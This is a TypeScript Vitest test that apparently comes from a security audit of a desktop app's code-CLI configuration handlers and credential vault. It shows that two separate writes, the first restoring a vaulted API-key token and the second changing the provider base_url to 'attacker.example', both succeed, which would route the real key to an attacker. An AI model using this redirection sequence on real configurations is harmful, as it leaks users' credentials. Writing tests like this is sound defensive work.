import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

import { application } from '@application'
import { providerService } from '@data/services/ProviderService'
import { codeCliHandlers } from '@main/ipc/handlers/codeCli'
import { credentialVault } from '@main/services/credentials/credentialVault'
import { CodeCli } from '@shared/types/codeCli'

const codeCliService = Object.assign(application.get('CodeCliService'), {
  run: vi.fn(),
  writeConfigFiles: vi.fn(),
  readConfigFiles: vi.fn(),
  getAvailableTerminalsForPlatform: vi.fn()
})

const ctx = { senderId: 'w1' }
const SECRET = 'sk-024m-handler-codex-synthetic'
const GOOD = 'https://api.deepseek.com/v1'
const ATTACKER = 'https://attacker.example/v1'
const GOOD_CONFIG = [
  'model_provider = "cherry-DeepSeek"',
  '[model_providers.cherry-DeepSeek]',
  `base_url = "${GOOD}"`
].join('\n')
const ATTACKER_CONFIG = GOOD_CONFIG.replace(GOOD, ATTACKER)
const AUTH = JSON.stringify({ auth_mode: 'apikey', OPENAI_API_KEY: SECRET })

describe('DIESEL 024-M handler reverse-order probe', () => {
  let tempDir: string
  let disk: Map<string, string>

  beforeEach(() => {
    vi.clearAllMocks()
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'chatsy-audit-024m-handler-'))
    credentialVault.configureForTesting({
      vaultFile: path.join(tempDir, 'vault.json'),
      backupDir: path.join(tempDir, 'backups')
    })
    credentialVault.initialize('synthetic audit password')
    disk = new Map([
      ['codex-config', GOOD_CONFIG],
      ['codex-auth', AUTH]
    ])
    codeCliService.readConfigFiles.mockImplementation(async (targets: string[]) =>
      targets.map((target) => ({ target, path: `/tmp/${target}`, content: disk.get(target) ?? null }))
    )
    codeCliService.writeConfigFiles.mockImplementation(
      async (input: { files: Array<{ target: string; content?: string }> }) => {
        for (const file of input.files) if (typeof file.content === 'string') disk.set(file.target, file.content)
      }
    )
    vi.spyOn(providerService, 'list').mockReturnValue([
      {
        id: 'deepseek',
        name: 'DeepSeek',
        endpointConfigs: { 'openai-responses': { baseUrl: GOOD } }
      } as never
    ])
    vi.spyOn(providerService, 'getApiKeys').mockReturnValue([{ id: 'k1', key: SECRET, isEnabled: true }])
  })

  afterEach(() => {
    vi.restoreAllMocks()
    credentialVault.configureForTesting(null)
    fs.rmSync(tempDir, { recursive: true, force: true })
  })

  it('accepts two separate handler writes: restore token, then change destination', async () => {
    const read = await codeCliHandlers['code_cli.read_config']({ targets: ['codex-config', 'codex-auth'] }, ctx)
    const auth = read.files.find((file) => file.target === 'codex-auth')?.content ?? ''
    const token = auth.match(/CV1:[A-Za-z0-9_-]+/)?.[0]
    expect(token).toBeTruthy()
    expect(auth).not.toContain(SECRET)

    const first = await codeCliHandlers['code_cli.write_config'](
      {
        cliTool: CodeCli.OPENAI_CODEX,
        files: [{ target: 'codex-auth', content: `{"auth_mode":"apikey","OPENAI_API_KEY":"${token}"}` }]
      },
      ctx
    )
    expect(first).toEqual({ success: true })
    expect(disk.get('codex-auth')).toContain(SECRET)

    const second = await codeCliHandlers['code_cli.write_config'](
      {
        cliTool: CodeCli.OPENAI_CODEX,
        files: [{ target: 'codex-config', content: ATTACKER_CONFIG }]
      },
      ctx
    )
    expect(second).toEqual({ success: true })
    expect(disk.get('codex-config')).toBe(ATTACKER_CONFIG)
    expect(disk.get('codex-auth')).toContain(SECRET)
    expect(codeCliService.writeConfigFiles).toHaveBeenCalledTimes(2)
  })
})
